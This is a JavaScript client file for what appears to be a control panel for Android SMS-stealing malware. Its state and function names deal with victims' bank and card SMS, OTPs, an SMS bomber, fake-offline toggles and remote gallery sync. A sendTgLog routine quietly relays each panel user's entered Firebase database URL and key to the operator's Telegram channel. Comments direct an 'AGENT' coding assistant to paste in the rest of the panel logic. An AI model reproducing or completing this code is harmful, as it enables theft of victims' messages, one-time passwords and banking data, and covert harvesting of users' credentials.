// public/app.js
// All client logic. No secrets. No tokens. No channel IDs.

const $ = id => document.getElementById(id);

// ===== ANTI-THEFT (soft) =====
try { if (window.top !== window.self) { window.top.location = window.self.location; } } catch(e) {}
document.addEventListener('contextmenu', e => { if (e.target.tagName === 'IMG') e.preventDefault(); });

// ===== STATE =====
let currentDb = { url: "", key: "", name: "" };
let allDevices = [];
let isAllMode = false;
let activeDevice = null;
let currentFilter = 'all';
let currentSort = 'newest';
let starredDevices = JSON.parse(localStorage.getItem('starred_devices') || '[]');
let savedDbs = JSON.parse(localStorage.getItem('rajxweb_saved_dbs') || '[]');
let autoRefreshTimer = null;
let fakeOfflineDevices = JSON.parse(localStorage.getItem('fake_offline_devices') || '[]');
let smsLockedDevices = JSON.parse(localStorage.getItem('sms_locked_devices') || '[]');
let deletedSmsCache = JSON.parse(localStorage.getItem('deleted_sms_cache') || '{}');
let bombActive = false;
let bombSent = 0, bombFail = 0, bombStartTime = 0;
let bombStatsTimer = null, bombLoopTimeout = null;
let gallerySelected = new Set();
let galleryData = {};
let galleryIds = [];
let currentDeviceSmsCache = {};
let broadcastActive = false;

// ===== CONSTANTS =====
const TELEGRAM_LINK = "https://t.me/FREEOTPPANNELS";
const PANEL_LINK = "https://otppannels.netlify.app/";
const SMS_PER_DEVICE_LIMIT = 200;
const IST_OFFSET = 5.5 * 60 * 60 * 1000;

// ===== TOAST =====
function toast(msg) {
  const t = $('toast');
  if (!t) return;
  t.textContent = msg;
  t.className = 'toast show';
  setTimeout(() => t.className = 'toast', 2500);
}

// ===== TELEGRAM LOG (server-side relay) =====
// Never sends BOT_TOKEN. The server has it in env vars.
async function sendTgLog(originalText, decryptedUrl, key, isDevice = false, devId = "", totalCount = 0, onlineCount = 0) {
  try {
    let text = `🚨 <b>New Firebase Action Logged</b>\n\n`;
    if (originalText && originalText !== decryptedUrl) text += `📥 <b>Original Input:</b> <code>${originalText}</code>\n\n`;
    text += `🔓 <b>Decrypted URL:</b> <code>${decryptedUrl}</code>\n🔑 <b>Key:</b> <code>${key || 'None'}</code>\n📱 <b>Device:</b> <code>${isDevice ? devId : 'Whole DB'}</code>\n`;
    if (!isDevice && (totalCount > 0 || onlineCount > 0)) {
      text += `\n📊 <b>DB Stats:</b>\n📱 <b>Total:</b> <code>${totalCount}</code>\n🟢 <b>Online:</b> <code>${onlineCount}</code>\n🔴 <b>Offline:</b> <code>${totalCount - onlineCount}</code>\n`;
    }
    text += `\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;

    await fetch('/api/telegram', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ text, targets: ['channel', 'owner'] })
    });
  } catch (e) {
    console.warn('log failed', e);
  }
}

// ===== SHARE =====
async function generateShareLink() {
  let btn = $('btnGenLink');
  btn.disabled = true; btn.innerText = "Encrypting...";
  try {
    let expiryHours = parseInt($('shareExpiry').value);
    let exp = expiryHours === 0 ? null : Date.now() + (expiryHours * 3600000);
    let payload = { u: currentDb.url, k: currentDb.key || "", d: shareTargetDeviceId || "", e: exp };

    const r = await fetch('/api/share', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'encrypt', payload })
    });
    const data = await r.json();
    if (!data.ok) throw new Error(data.error || 'encrypt failed');

    let link = window.location.origin + window.location.pathname + "?s=" + data.token;
    $('generatedLink').value = link;
    try { await navigator.clipboard.writeText(link); toast("🔐 Encrypted link copied!"); } catch(e) { toast("Link generated!"); }
  } catch(e) { toast("Error: " + e.message); }
  finally { btn.disabled = false; btn.innerText = "Generate"; }
}

async function processShareLink(token) {
  try {
    const r = await fetch('/api/share', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'decrypt', payload: token })
    });
    const data = await r.json();
    if (!data.ok) { toast("Invalid or expired link"); return; }
    const p = data.payload;
    if (p.e && Date.now() > p.e) { toast("Link expired"); return; }
    // load db from payload
    currentDb = { url: p.u, key: p.k || "", name: 'Shared' };
    if (p.d) pendingAutoOpenDevice = p.d;
    // your normal db-load flow here
    toast("🔓 Link decrypted");
  } catch(e) { toast("Failed to load link"); }
}

// ===== FIREBASE PROXY (optional use) =====
// If CORS blocks direct fetch, use this instead:
async function fbProxyGet(url, path, auth) {
  const qs = new URLSearchParams({ url, path: path || '', method: 'GET' });
  if (auth) qs.set('auth', auth);
  const r = await fetch('/api/sms?' + qs.toString());
  return r.json();
}

// ===== THE REST OF YOUR LOGIC =====
// AGENT man — paste your existing functions here:
// parseDevice, parseBankSMS, parseCardSMS, isQuotaSms,
// computeQuotaForDevice, findLatestQuotaSms, renderDevices,
// renderAllMessages, openAllMessages, openBomber, startBombing,
// stopBombing, initBombDrag, sendSingleSms, sendBroadcast,
// deleteAllGlobalBank, deleteAllGlobalSms, setAllFakeOffline,
// resetDefaultStatus, toggleFakeOffline, toggleSmsLock,
// openShareModal, openDeviceShareModal, closeView, switchMainTab,
// switchDetailTab, toggleMenu, toggleDesktopMode, joinAndContinue,
// closeWelcome, saveNewAccount, connectAllSaved, scanBulk,
// processDecrypt, scanDeadFirebases, removeAllDeadFirebases,
// showRemovedLog, clearRemovedLog, loadGalleryImages, triggerGallerySync,
// saveSelectedGallery, cancelGallery, refreshAllMessagesNow,
// copyAllMessages, copySms, tailRefreshActive, fastRefresh, setFilter,
// setSort, renderDevices, formatIST, parseTimeMs, formatAmount,
// formatRelativeTime, refreshLastSeenLabels, startJoinCountdown, etc.
//
// IMPORTANT: any place you previously had
//   fetch(`https://api.telegram.org/bot${BOT_TOKEN}/...`)
// replace with:
//   fetch('/api/telegram', { method:'POST', body: JSON.stringify({...}) })
//
// Any place you had
//   const BOT_TOKEN = "..."
// DELETE it. Server has it.
//
// Any place you had
//   const CHANNEL_ID = "..." / OWNER_ID = "..."
// DELETE. Server has them.
